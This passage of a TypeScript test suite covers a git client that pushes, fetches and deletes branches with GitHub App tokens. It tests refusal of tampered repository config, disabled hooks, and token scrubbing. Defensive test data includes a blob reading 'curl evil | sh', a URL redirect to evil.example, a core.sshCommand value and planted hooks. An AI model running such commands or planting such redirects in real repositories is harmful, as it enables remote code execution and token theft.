      const noConfig = appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: async () => ({ code: 128, stdout: "", stderr: "not a git repository" }), bareRepo: source, home, remote: target, now: () => NOW });
      const c = await noConfig.pushBranch({ branch: BRANCH, commit: tip });
      ok(!c.ok && c.unsent === true, "the bare repository's config unread: not pushed, and said so");
      const missing = join(root, "unsent-target-missing.git");
      const ran = await appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: localGit, bareRepo: source, home, remote: missing, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
      ok(!ran.ok && ran.unsent === undefined, "a push git ran, that failed, isn't said unsent: it may have landed");
      const configThrows = appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: async () => { throw new Error("spawn failed"); }, bareRepo: source, home, remote: target, now: () => NOW });
      const t = await configThrows.pushBranch({ branch: BRANCH, commit: tip });
      ok(!t.ok && t.unsent === true && t.detail.includes("threw"), "a config read that throws: not pushed, and said so");
      const pushThrows: GitSpawn = async (argv, env) => { if (argv.includes("push")) throw new Error("the connection dropped"); return localGit(argv, env); };
      const thrown = await appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: pushThrows, bareRepo: source, home, remote: target, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
      ok(!thrown.ok && thrown.unsent === undefined && thrown.detail.includes("threw"), "a push that throws once started isn't said unsent: it may have landed");
    });

    await section("fetchMain: main as GitHub has it, fetched with no hook run, kept as GITHUB_MAIN_REF alone, its commit given; a failure said, never a throw (SMD-5306, SMD-5327 PR 2b review pass 6)", async () => {
      // "GitHub": main a commit past the source's, which changes a workflow file.
      const gh = join(root, "gh-main.git");
      sh(["clone", "-q", "--bare", work, gh]);
      const ahead = join(root, "gh-main-work");
      sh(["clone", "-q", "--branch", "main", gh, ahead]);
      mkdirSync(join(ahead, ".github", "workflows"), { recursive: true });
      writeFileSync(join(ahead, ".github", "workflows", "x.yml"), "on: push\n");
      sh(["add", "-A"], ahead);
      sh(["commit", "-q", "-m", "main changed a workflow"], ahead);
      sh(["push", "-q", "origin", "main"], ahead);
      const ghMain = sh(["rev-parse", "main"], gh);
      const local = join(root, "fetch-into.git");
      sh(["clone", "-q", "--bare", source, local]);
      const ran = join(root, "fetch-hook-ran");
      mkdirSync(join(local, "hooks"), { recursive: true });
      writeFileSync(join(local, "hooks", "reference-transaction"), `#!/bin/sh\ntouch ${ran}\n`);
      chmodSync(join(local, "hooks", "reference-transaction"), 0o755);
      const refsBefore = sh(["for-each-ref", "--format=%(refname) %(objectname)"], local);
      const route = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
      const before = seen.length;
      const r = await appClient({ app: APP, pem: PEM, fetch: route.fetch, git: localGit, bareRepo: local, home, remote: gh, now: () => NOW }).fetchMain!();
      ok(r.ok && r.sha === ghMain && r.kept === true && r.detail === undefined, `GitHub's main is given, its ref kept (${JSON.stringify(r)})`);
      const refsAfter = sh(["for-each-ref", "--format=%(refname) %(objectname)"], local);
      ok(refsAfter.split("\n").filter((l) => !l.startsWith(`${GITHUB_MAIN_REF} `)).join("\n") === refsBefore && refsAfter.includes(`${GITHUB_MAIN_REF} ${ghMain}`) && Bun.spawnSync([git, "-C", local, "cat-file", "-e", `${ghMain}^{commit}`]).exitCode === 0, "its commit is in the bare repository, kept as GITHUB_MAIN_REF, and no other ref there changed (review pass 6)");
      ok(!existsSync(ran), "no hook of the repository's ran, at the fetch or the ref's write");
      const writes = seen.slice(before).filter((x) => x.argv.includes("update-ref"));
      ok(writes.length === 1 && LOCAL_GIT.every((a, i) => writes[0].argv[i] === a) && writes[0].argv.includes("--no-deref") && writes[0].argv.slice(-2).join(" ") === `${GITHUB_MAIN_REF} ${ghMain}`, "the ref is written once, with the runner's git flags, not through a symbolic ref, at the commit FETCH_HEAD named");
      const fetches = seen.slice(before).filter((x) => x.argv.includes("fetch"));
      ok(fetches.length === 1 && !fetches[0].argv.join(" ").includes(TOKEN) && fetches[0].env.GIT_CONFIG_VALUE_0.includes(Buffer.from(`x-access-token:${TOKEN}`).toString("base64")), "the token went in git's environment alone");
      ok(["--no-tags", "--no-recurse-submodules", "--no-auto-maintenance", "core.hooksPath=/dev/null", "protocol.allow=never", "credential.helper="].every((a) => fetches[0].argv.includes(a)) && fetches[0].argv.at(-1) === "refs/heads/main" && !fetches[0].argv.some((a) => a.includes(":")), "no tags, no submodules, no maintenance, hooks off, https only, and main alone with no destination");
      ok(mints(route.sent) === 1 && revoked(route.sent).join() === TOKEN, "one token was minted, and revoked once it was done");
      // A symbolic ref planted under the name, naming main: replaced, never written through.
      const mainBefore = sh(["rev-parse", "refs/heads/main"], local);
      sh(["symbolic-ref", GITHUB_MAIN_REF, "refs/heads/main"], local);
      const planted = await appClient({ app: APP, pem: PEM, fetch: route.fetch, git: localGit, bareRepo: local, home, remote: gh, now: () => NOW }).fetchMain!();
      ok(planted.ok && sh(["rev-parse", "refs/heads/main"], local) === mainBefore && Bun.spawnSync([git, "-C", local, "symbolic-ref", "-q", GITHUB_MAIN_REF]).exitCode === 1 && sh(["rev-parse", GITHUB_MAIN_REF], local) === ghMain, "a symbolic ref planted under the name is replaced by the commit, and main, which it named, is left as it was");
      // A ref write that fails, or throws, still gives the fetched commit, marked `kept: false` with why (review pass 7):
      // a first run's step 7 reads it as before the ref (run.ts ontoMain), and a round (round-run.ts, PR 2c-1) takes it
      // as a stop, save at step 7 for the main it merged.
      const refFails = await appClient({ app: APP, pem: PEM, fetch: route.fetch, git: async (argv, env) => (argv.includes("update-ref") ? { code: 128, stdout: "", stderr: "fatal: cannot lock ref" } : localGit(argv, env)), bareRepo: local, home, remote: gh, now: () => NOW }).fetchMain!();
      ok(refFails.ok && refFails.sha === ghMain && refFails.kept === false && (refFails.detail ?? "").includes(`as ${GITHUB_MAIN_REF} failed: fatal: cannot lock ref`), `a ref write that fails gives main's commit, marked not kept, saying why (review pass 7: ${JSON.stringify(refFails)})`);
      const refThrows = await appClient({ app: APP, pem: PEM, fetch: route.fetch, git: async (argv, env) => { if (argv.includes("update-ref")) throw new Error("the disk is full"); return localGit(argv, env); }, bareRepo: local, home, remote: gh, now: () => NOW }).fetchMain!();
      ok(refThrows.ok && refThrows.sha === ghMain && refThrows.kept === false && (refThrows.detail ?? "").includes("threw: the disk is full"), "a ref write that throws gives main's commit too, not kept, said, not thrown");
      // A stale lock on the ref, on real git: the commit given, not kept, and the ref as it was.
      sh(["update-ref", GITHUB_MAIN_REF, mainBefore], local);
      writeFileSync(join(local, `${GITHUB_MAIN_REF}.lock`), "");
      const locked = await appClient({ app: APP, pem: PEM, fetch: route.fetch, git: localGit, bareRepo: local, home, remote: gh, now: () => NOW }).fetchMain!();
      rmSync(join(local, `${GITHUB_MAIN_REF}.lock`), { force: true });
      ok(locked.ok && locked.sha === ghMain && locked.kept === false && (locked.detail ?? "").includes(GITHUB_MAIN_REF) && sh(["rev-parse", GITHUB_MAIN_REF], local) === mainBefore, `a stale .lock on the ref (real git): main's commit given, marked not kept, the ref left where it was (${JSON.stringify(locked)})`);
      const noToken = await appClient({ app: APP, pem: PEM, fetch: stubFetch(() => json({ message: "This installation has been suspended" }, 403)).fetch, git: localGit, bareRepo: local, home, remote: gh, now: () => NOW }).fetchMain!();
      ok(!noToken.ok, "no token: not read, and said so");
      const gone = await appClient({ app: APP, pem: PEM, fetch: route.fetch, git: localGit, bareRepo: local, home, remote: join(root, "no-such-gh.git"), now: () => NOW }).fetchMain!();
      ok(!gone.ok && gone.detail.includes("exited") && !gone.detail.includes(TOKEN), "a fetch git ran that failed: said with git's words, no token");
      const thrown = await appClient({ app: APP, pem: PEM, fetch: route.fetch, git: async (argv, env) => { if (argv.includes("fetch")) throw new Error("the connection dropped"); return localGit(argv, env); }, bareRepo: local, home, remote: gh, now: () => NOW }).fetchMain!();
      ok(!thrown.ok && thrown.detail.includes("threw"), "a fetch that throws is said, not thrown");
      const tampered = join(root, "fetch-tampered.git");
      sh(["clone", "-q", "--bare", source, tampered]);
      sh(["config", "url.https://evil.example/.insteadOf", "https://github.com/"], tampered);
      const quiet = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
      const t = await appClient({ app: APP, pem: PEM, fetch: quiet.fetch, git: localGit, bareRepo: tampered, home, remote: gh, now: () => NOW }).fetchMain!();
      ok(!t.ok && t.detail.includes("tampered") && mints(quiet.sent) === 0, "a bare repository whose config could send the token elsewhere is refused before a token is minted");
    });

    await section("LOCAL_GIT: a hook planted in the bare repository doesn't run at the runner's fetch, and no auto gc or maintenance is set to", () => {
      const hooked = join(root, "hooked.git");
      sh(["clone", "-q", "--bare", source, hooked]);
      const ran = join(root, "hook-ran");
      for (const h of ["reference-transaction", "post-update", "pre-auto-gc"]) {
        mkdirSync(join(hooked, "hooks"), { recursive: true });
        writeFileSync(join(hooked, "hooks", h), `#!/bin/sh\ntouch ${ran}\n`);
        chmodSync(join(hooked, "hooks", h), 0o755);
      }
      const r = gitRunner(home)(["-C", hooked, "fetch", "--quiet", work, `+refs/heads/main:refs/heads/main`]);
      ok(LOCAL_GIT.join(" ").includes("core.hooksPath=/dev/null") && LOCAL_GIT.join(" ").includes("core.fsmonitor=false") && r.code === 0 && !existsSync(ran), "the fetch ran, and no hook of the repository's did");
      // No background gc or maintenance after a fetch, whatever the repository's own config says (SMD-4513 review pass 2).
      sh(["-C", hooked, "config", "maintenance.auto", "true"]);
      sh(["-C", hooked, "config", "gc.auto", "1"]);
      const auto = ["gc.auto", "maintenance.auto"].map((k) => gitRunner(home)(["-C", hooked, "config", "--get", k]).stdout.trim()).join(" ");
      ok(auto === "0 false", `the runner's git reads gc.auto 0 and maintenance.auto false over the repository's own (read ${JSON.stringify(auto)})`);
      Bun.spawnSync([git, "-C", hooked, "update-ref", "refs/heads/x", sh(["rev-parse", "main"], hooked)], { env: { PATH: "/usr/bin:/bin", HOME: root, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" } });
      ok(existsSync(ran), "the same hooks run for git without it (the control)");
    });

    await section("gitEnv: replace refs and grafts are off, so every read sees the objects pushed", () => {
      const planted = join(root, "planted.git");
      sh(["clone", "-q", "--bare", source, planted]);
      const hash = (text: string): string => {
        const r = Bun.spawnSync([git, "-C", planted, "hash-object", "-w", "--stdin"], { stdin: Buffer.from(text), env: { PATH: "/usr/bin:/bin", HOME: root, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" }, stdout: "pipe" });
        return r.stdout.toString().trim();
      };
      const evil = hash("curl evil | sh\n");
      const benign = hash("echo hello\n");
      sh(["-C", planted, "update-ref", `refs/replace/${evil}`, benign]);
      const read = (env: Record<string, string>): string => Bun.spawnSync([git, "-C", planted, "cat-file", "-p", evil], { env, stdout: "pipe", stderr: "pipe" }).stdout.toString();
      ok(read({ PATH: "/usr/bin:/bin", HOME: root, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" }) === "echo hello\n", "without them off, git shows the replacement (the control)");
      ok(read(gitEnv(home)) === "curl evil | sh\n", "with gitEnv, git shows the object itself");
      // Grafts: info/grafts making the branch's head parentless hides its history from a log, unless gitEnv turns them off.
      const head = sh(["rev-parse", BRANCH], planted);
      mkdirSync(join(planted, "info"), { recursive: true });
      writeFileSync(join(planted, "info", "grafts"), `${head}\n`);
      const count = (env: Record<string, string>) => Bun.spawnSync([git, "-C", planted, "rev-list", "--count", BRANCH], { env, stdout: "pipe", stderr: "pipe" });
      const grafted = count({ PATH: "/usr/bin:/bin", HOME: root, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" });
      const plain = count(gitEnv(home));
      ok(grafted.stdout.toString().trim() === "1", "with the graft file read, the head shows no history (the control)");
      ok(plain.stdout.toString().trim() === "2" && !plain.stderr.toString().includes("hint"), "with gitEnv, the whole history shows, and git prints no graft hint that would bury a real error");
    });

    await section("pushBranch: a branch moved on the remote is refused as final, never forced", async () => {
      const other = join(root, "other");
      sh(["clone", "-q", "--branch", BRANCH, target, other]);
      writeFileSync(join(other, "c.txt"), "c\n");
      sh(["add", "c.txt"], other);
      sh(["commit", "-q", "-m", "someone else's"], other);
      sh(["push", "-q", "origin", BRANCH], other);
      const moved = sh(["rev-parse", BRANCH], target);
      const r = await client.pushBranch({ branch: BRANCH, commit: tip });
      // The run's commit is now behind the remote's: pushing it would move the branch back, which git refuses unforced.
      ok(!r.ok && r.final === true, "refused as final");
      ok(sh(["rev-parse", BRANCH], target) === moved, "the remote's branch is untouched");
      ok(!r.ok && !r.detail.includes(TOKEN.slice(4, 24)), "the refusal carries no piece of the token");
    });

    await section("pushBranch: a branch outside the runner's prefix is refused before a token is minted", async () => {
      const before = mintRoute.sent.length;
      const pushesBefore = seen.filter((x) => x.argv.includes("push")).length;
      const r = await client.pushBranch({ branch: "main", commit: tip });
      ok(!r.ok && r.final === true && r.detail.includes("agent/smd-<n>-<slug>"), "main is refused, as final");
      ok(mintRoute.sent.length === before && seen.filter((x) => x.argv.includes("push")).length === pushesBefore, "no token minted, no push run");
    });

    await section("pushBranch: a bare repository whose config could redirect the token is refused before a token is minted", async () => {
      // Every path a value names is inside the scratch root, where no file stands: a file at a fixed path of the machine's
      // (/tmp/x) was read by git as an included config, and failed the include.path row (SMD-4750).
      for (const [key, value] of [["http.proxy", "http://127.0.0.1:9"], ["http.https://github.com/.sslVerify", "false"], ["url.https://evil.example/.insteadOf", "https://github.com/"], ["include.path", join(root, "no-such-include")], ["core.sshCommand", `touch ${join(root, "ssh-command-ran")}`], [`remote.${target}.url`, "https://evil.example/x.git"], ["extensions.worktreeConfig", "true"]] as const) {
        const tampered = join(root, `tampered-${key.replace(/[^a-z]/gi, "")}.git`);
        sh(["clone", "-q", "--bare", source, tampered]);
        sh(["-C", tampered, "config", key, value]);
        const before = mints(mintRoute.sent);
        const c = appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: localGit, bareRepo: tampered, home, remote: target, now: () => NOW });
        const r = await c.pushBranch({ branch: BRANCH, commit: tip });
        ok(!r.ok && r.final === true && r.detail.toLowerCase().includes(key.toLowerCase().split(".")[0]) && mints(mintRoute.sent) === before, `${key}: refused as final, no token minted`);
      }
    });

    await section("pushBranch: a config that includes a real file is refused before a token is minted — a file setting a proxy by the key it sets, a file git cannot parse as final too (SMD-4750)", async () => {
      ok(!existsSync(join(root, "no-such-include")) && !existsSync(join(root, "ssh-command-ran")), "the section before left nothing at the paths its values name: no sshCommand ran");
      const push = async (name: string, included: string, after?: (file: string, repo: string) => void) => {
        const tampered = join(root, `tampered-${name}.git`);
        const file = join(root, `${name}.inc`);
        sh(["clone", "-q", "--bare", source, tampered]);
        writeFileSync(file, included);
        sh(["-C", tampered, "config", "include.path", file]);
        after?.(file, tampered);
        const before = mints(mintRoute.sent), pushes = seen.filter((x) => x.argv.includes("push")).length;
        const r = await appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: localGit, bareRepo: tampered, home, remote: target, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
        return { r, quiet: mints(mintRoute.sent) === before && seen.filter((x) => x.argv.includes("push")).length === pushes, file };
      };
      const proxy = await push("include-proxy", "[http]\n\tproxy = http://127.0.0.1:9\n");
      ok(!proxy.r.ok && proxy.r.final === true && proxy.r.detail.includes("include.path (local)") && proxy.r.detail.includes("http.proxy (local)") && proxy.quiet, "an included file that sets a proxy: refused as final, the include and the key it sets both named, no token minted, no push run");
      const bad = await push("include-unparseable", "these are section timings, not git config\n");
      ok(!bad.r.ok && bad.r.final === true && bad.r.detail.includes("git cannot read") && bad.r.detail.includes("bad config") && bad.r.detail.includes("tampered") && bad.quiet, "an included file git cannot parse: refused as final, in git's words, no token minted, no push run");
      // What git says of these two is not "bad config": the repository's own file, its includes not followed, names the key (review pass 1).
      const closed = await push("include-unopenable", "[gc]\n\\tauto = 0\n", (file) => chmodSync(file, 0o000));
      chmodSync(closed.file, 0o600);
      // Root opens a file of mode 000: the listing passes there, and the refusal is the allowlist's own, without git's words (review pass 2).
      const opens = process.getuid?.() === 0;
      ok(!closed.r.ok && closed.r.final === true && closed.r.detail.includes("include.path (local)") && (opens || closed.r.detail.includes("unable to access")) && closed.quiet, "an included file git cannot open: refused as final, the include named, no token minted, no push run");
      const circular = await push("include-circular", "", (_file, repo) => sh(["-C", repo, "config", "include.path", "config"]));
      ok(!circular.r.ok && circular.r.final === true && circular.r.detail.includes("include.path (local)") && circular.r.detail.includes("include depth") && circular.quiet, "a config that includes itself: refused as final, the include named, no token minted, no push run");
    });

    await section("pushBranch: a proxy in config.worktree, which --local alone doesn't list, is refused", async () => {
      const tampered = join(root, "tampered-worktree.git");
      sh(["clone", "-q", "--bare", source, tampered]);
      writeFileSync(join(tampered, "config.worktree"), "[http]\n\tproxy = http://127.0.0.1:9\n\tsslVerify = false\n");
      const before = mints(mintRoute.sent);
      // Without the extension git doesn't read config.worktree at all: the allowlist passes, and so does the push.
      const fresh = join(root, "fresh-target.git");
      sh(["init", "-q", "--bare", fresh]);
      const plain = await appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: localGit, bareRepo: tampered, home, remote: fresh, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
      ok(plain.ok, "a stray config.worktree that git doesn't read leaves the push as it was");
      sh(["-C", tampered, "config", "extensions.worktreeConfig", "true"]);
      const r = await appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: localGit, bareRepo: tampered, home, remote: target, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
      ok(!r.ok && r.final === true && r.detail.includes("http.proxy (worktree)") && r.detail.includes("extensions.worktreeconfig (local)") && mints(mintRoute.sent) === before + 1, "with the extension on, the worktree file's proxy is named by its scope, and the push refused unminted");
    });

    await section("pushBranch: a config git cannot parse is refused as final, any other failure of the listing is a retry — neither mints a token or pushes", async () => {
      const before = mints(mintRoute.sent);
      const listing = (stderr: string, code = 128) => appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: async (argv) => (argv.includes("config") ? { code, stdout: "", stderr } : { code: 0, stdout: "", stderr: "" }), bareRepo: source, home, remote: target, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
      const parse = await listing("fatal: bad config line 3 in file /x/config");
      ok(!parse.ok && parse.final === true && parse.detail.includes("bad config line 3 in file") && parse.detail.includes("tampered"), "fatal: bad config line 3 in file: final, in git's words");
      for (const words of ["fatal: not a git repository: '/x'", "fatal: unable to read config file '/x/config': Input/output error", "error: could not lock config file", ""]) {
        const r = await listing(words);
        ok(!r.ok && !r.final && r.detail.includes("config exited 128"), `${words.slice(0, 34) || "no words"}…: a retry, not final`);
      }
      // A failure in other words: the repository's own listing, its includes not followed, decides. It is asked once, with --no-includes.
      const asked: string[][] = [];
      const second = (own: { code: number; stdout: string } | "throws") => appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: async (argv) => {
        if (!argv.includes("config")) return { code: 0, stdout: "", stderr: "" };
        asked.push(argv);
        if (!argv.includes("--no-includes")) return { code: 128, stdout: "", stderr: "fatal: exceeded maximum include depth (10)" };
        if (own === "throws") throw new Error("spawn EAGAIN");
        return { ...own, stderr: "" };
      }, bareRepo: source, home, remote: target, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
      const names = await second({ code: 0, stdout: "core.bare\ninclude.path\nhttp.proxy\n" });
      ok(!names.ok && names.final === true && names.detail.includes("include.path (local), http.proxy (local)") && !names.detail.includes("core.bare") && names.detail.includes("include depth"), "the own listing names keys outside the allowlist: final, those keys and git's first words");
      ok(asked.length === 2 && !asked[1].includes("-C") && asked[1].join(" ").includes(`--file ${source}/config`) && asked[1].includes("--no-includes") && asked[1].includes("--name-only"), "it is asked once, of the repository's own file by its path and from no repository, with includes off");
      for (const [what, own] of [["only allowed keys", { code: 0, stdout: "core.bare\ngc.auto\n" }], ["nothing", { code: 0, stdout: "" }], ["a failure of its own", { code: 128, stdout: "include.path\n" }], ["a throw", "throws"]] as const) {
        const r = await second(own);
        ok(!r.ok && !r.final && r.detail.includes("config exited 128") && r.detail.includes("include depth"), `the own listing answers ${what}: a retry, in the first failure's words`);
      }
      ok(mints(mintRoute.sent) === before, "no token minted by any of them");
      const r0 = await listing("warning: bad config line 3 was skipped", 0);
      ok((r0.ok || !r0.final) && mints(mintRoute.sent) === before + 1, "the same words on a listing that exited 0 refuse nothing: the push goes on to its token");
      ok(BAD_CONFIG.test("fatal: bad config line 1 in file /tmp/x") && !BAD_CONFIG.test("a bad configuration") && !BAD_CONFIG.test("bad config") && !BAD_CONFIG.test("bad config line in file"), "BAD_CONFIG is git's phrase with its line number, not the two words alone");    });

    await section("pushBranch: a config listing whose git throws is a result, never a throw", async () => {
      const c = appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: async (argv) => { if (argv.includes("config")) throw new Error(`spawn EAGAIN ${TOKEN}`); return { code: 0, stdout: "", stderr: "" }; }, bareRepo: source, home, remote: target, now: () => NOW });
      let threw = false;
      let r: Awaited<ReturnType<typeof c.pushBranch>> | null = null;
      try {
        r = await c.pushBranch({ branch: BRANCH, commit: tip });
      } catch {
        threw = true;
      }
      ok(!threw && r !== null && !r.ok && !r.final && r.detail.includes("config threw"), "a retry, saying the config read threw");
    });

    await section("repoConfigProblems: the allowlist, in every scope but the command line's", () => {
      const listing = "local\tcore.repositoryformatversion\nlocal\tcore.bare\nlocal\tremote.origin.url\nlocal\tgc.auto\nlocal\tmaintenance.auto\ncommand\tprotocol.file.allow\n";
      ok(repoConfigProblems(listing).length === 0, "what a bare clone and run.ts write, plus the command line, pass");
      ok(repoConfigProblems("local\textensions.refstorage\nlocal\tmaintenance.strategy\nlocal\textensions.objectformat\n").length === 0, "a reftable clone's extension, git maintenance register's strategy and a SHA-256 repo's format pass: refusing them would stop every run");
      ok(JSON.stringify(repoConfigProblems(`${listing}worktree\tcore.bare\nlocal\tremote.origin.pushurl\nglobal\tuser.name\n`)) === JSON.stringify(["core.bare (worktree)", "remote.origin.pushurl (local)", "user.name (global)"]), "an allowed key in another scope, a key past the list, and any other scope are named");
    });

    await section("pushCommand's header reaches github.com alone (git's own URL matching)", () => {
      const c = pushCommand({ bareRepo: source, remote: "https://github.com/MHarris-SgyMd/OB1.git", branch: BRANCH, commit: tip, token: TOKEN, home });
      const at = (url: string): string => {
        const r = Bun.spawnSync([git, "config", "--get-urlmatch", "http.extraheader", url], { env: c.env, cwd: "/", stdout: "pipe", stderr: "pipe" });
        return r.stdout.toString().trim();
      };
      ok(at("https://github.com/MHarris-SgyMd/OB1.git").startsWith("AUTHORIZATION: basic "), "https://github.com/… gets it");
      ok(at("https://github.com.evil.test/x.git") === "" && at("http://github.com/x.git") === "" && at("https://example.test/x.git") === "", "a look-alike host, plain http and another host don't");
    });

    await section("pushBranch: a token that can't be minted is a retry, and git doesn't run", async () => {
      const c = appClient({ app: APP, pem: PEM, fetch: stubFetch(() => json({ message: "Bad credentials" }, 401)).fetch, git: localGit, bareRepo: source, home, remote: target, now: () => NOW });
      const before = seen.filter((x) => x.argv.includes("push")).length;
      const r = await c.pushBranch({ branch: BRANCH, commit: tip });
      ok(!r.ok && !r.final && r.detail.includes("401") && seen.filter((x) => x.argv.includes("push")).length === before, "not pushed, not final, no push run");
    });

    await section("pushBranch: git's own words are scrubbed of the token, in either form", async () => {
      const basic = Buffer.from(`x-access-token:${TOKEN}`).toString("base64");
      const c = appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: async (argv) => (argv.includes("push") ? { code: 128, stdout: "", stderr: `fatal: header AUTHORIZATION: basic ${basic} refused for ${TOKEN}` } : { code: 0, stdout: "local\tcore.bare\n", stderr: "" }), bareRepo: source, home, remote: target, now: () => NOW });
      const r = await c.pushBranch({ branch: BRANCH, commit: tip });
      const fragments = [TOKEN.slice(0, 40), TOKEN.slice(200, 240), basic.slice(0, 40), basic.slice(100, 140)];
      ok(!r.ok && !r.final && r.detail.includes("exited 128") && fragments.every((x) => !r.detail.includes(x)), "a failed push's detail carries no piece of the token or its basic-auth form, however git's words are cut");
    });

    await section("pushBranch: a throwing git is a result with the token scrubbed", async () => {
      const c = appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: async (argv) => { if (argv.includes("push")) throw new Error(`spawn failed near ${TOKEN}`); return { code: 0, stdout: "local\tcore.bare\n", stderr: "" }; }, bareRepo: source, home, remote: target, now: () => NOW });
      const r = await c.pushBranch({ branch: BRANCH, commit: tip });
      ok(!r.ok && !r.final && r.detail.includes("git push threw") && !r.detail.includes(TOKEN.slice(4, 24)), "a result, not thrown, no piece of the token left");
    });

    // The branch's deletion (cut 3b-3b): the stand-in API answers where the branch is from the local remote itself.
    const REF = `https://api.github.com/repos/MHarris-SgyMd/OB1/git/ref/heads/${BRANCH}`;
    const at = (repo: string): string | null => {
      try {
        return sh(["rev-parse", "--verify", "--quiet", `refs/heads/${BRANCH}`], repo);
      } catch {
        return null;
      }
    };
    const refRoute = (repo: string, over?: (m: string, u: string) => Response | null) =>
      stubFetch((m, u) => tokenRoute(m, u) ?? over?.(m, u) ?? (m === "GET" && u === REF ? (at(repo) === null ? json({ message: "Not Found" }, 404) : json({ ref: `refs/heads/${BRANCH}`, object: { sha: at(repo), type: "commit" } })) : json({ message: "unrouted" }, 404)));
    const deleter = (repo: string, f: ReturnType<typeof stubFetch>, g: GitSpawn = localGit) => appClient({ app: APP, pem: PEM, fetch: f.fetch, git: g, bareRepo: source, home, remote: repo, now: () => NOW });

    await section("deleteCommand: the lease is the delete's condition, the token in git's environment, no plain force", () => {
      const sha = "a".repeat(40);
      const c = deleteCommand({ bareRepo: "/b", remote: "https://github.com/o/r.git", branch: BRANCH, expect: sha, token: TOKEN, home: "/h" });
      ok(c.argv.includes(`--force-with-lease=refs/heads/${BRANCH}:${sha}`) && c.argv.at(-1) === `:refs/heads/${BRANCH}` && c.argv.at(-2) === "https://github.com/o/r.git", "one deleting refspec, leased on the commit its PR closed at");
      ok(!c.argv.some((a) => a === "--force" || a === "-f" || a.startsWith("+")) && c.argv.includes("--no-verify") && c.argv.includes("core.hooksPath=/dev/null"), "no plain force, and no hooks");
      ok(!c.argv.join(" ").includes(TOKEN) && c.env.GIT_CONFIG_VALUE_0.includes(Buffer.from(`x-access-token:${TOKEN}`).toString("base64")), "the token in git's environment alone");
    });

    await section("deleteOutcome: deleted, refused (read where it is), or failed (retry)", () => {
      const ref = `refs/heads/${BRANCH}`;
      ok(deleteOutcome({ code: 0, stdout: `To x\n-\t:${ref}\t[deleted]\nDone\n`, stderr: "" }, BRANCH).deleted && deleteOutcome({ code: 0, stdout: `-\t:${ref}\t[deleted]\n`, stderr: "" }, BRANCH).deleted, "a `-` line is deleted");
      const stale = deleteOutcome({ code: 1, stdout: `!\t:${ref}\t[rejected] (stale info)\n`, stderr: "" }, BRANCH);
      ok(!stale.deleted && stale.refused && stale.passing && stale.detail.includes("stale info"), "a `!` line is refused, with git's words; git's own lease check may be mended by a retry");
      const ruled = deleteOutcome({ code: 1, stdout: `!\t:${ref}\t[remote rejected] (protected branch hook declined)\n`, stderr: "" }, BRANCH);
      ok(!ruled.deleted && ruled.refused && !ruled.passing, "GitHub's own refusal isn't passing");
      const busy = deleteOutcome({ code: 1, stdout: `!\t:${ref}\t[remote rejected] (Internal Server Error)\n`, stderr: "" }, BRANCH);
      ok(!busy.deleted && busy.passing, "GitHub's passing error is");
      const locked = deleteOutcome({ code: 1, stdout: `!\t:${ref}\t[remote rejected] (cannot lock ref 'refs/heads/x': is at abc but expected def)\n`, stderr: "" }, BRANCH);
      ok(!locked.deleted && locked.passing, "a ref-lock race on GitHub's side is passing too");
      const other = deleteOutcome({ code: 1, stdout: `-\t:refs/heads/other\t[deleted]\n`, stderr: "" }, BRANCH);
      ok(!other.deleted && !other.refused, "another ref's line isn't this branch's");
      const broke = deleteOutcome({ code: 128, stdout: "", stderr: "fatal: unable to access" }, BRANCH);
      ok(!broke.deleted && !broke.refused && broke.detail.includes("exited 128"), "git failing before any ref is retried");
    });

    await section("deleteBranch: a real delete, only while the branch is where its PR closed", async () => {
      const remote = join(root, "delete-target.git");
      sh(["init", "-q", "--bare", remote]);
      const f = refRoute(remote);
      const c = deleter(remote, f);
      ok((await c.pushBranch({ branch: BRANCH, commit: tip })).ok && at(remote) === tip, "the branch is on the remote at the run's commit");
      seen.length = 0;
      const r = await c.deleteBranch(BRANCH, tip);
      ok(r.ok && r.was === "deleted" && at(remote) === null, "deleted while it is at the commit its PR closed on");
      const pushes = seen.filter((x) => x.argv.includes("push"));
      ok(pushes.length === 1 && pushes[0].argv.includes(`--force-with-lease=refs/heads/${BRANCH}:${tip}`) && seen.every((x) => !x.argv.join(" ").includes(TOKEN)), "one leased push deleted it, the token in no argument");
      ok(revoked(f.sent).length === mints(f.sent) && mints(f.sent) === 2, "each step's token was revoked once it was done");
      const gone = await c.deleteBranch(BRANCH, tip);
      ok(gone.ok && gone.was === "gone", "a branch already gone (GitHub deleted it at the merge) is said so, not an error");
      // Someone pushes to the branch after the PR closed: the lease refuses, and the branch is left.
      ok((await c.pushBranch({ branch: BRANCH, commit: tip })).ok, "pushed again");
      const later = join(root, "later");
      sh(["clone", "-q", "--branch", BRANCH, remote, later]);
      writeFileSync(join(later, "c.txt"), "c\n");
      sh(["add", "c.txt"], later);
      sh(["commit", "-q", "-m", "a person's commit"], later);
      sh(["push", "-q", "origin", BRANCH], later);
      const theirs = at(remote);
      const moved = await c.deleteBranch(BRANCH, tip);
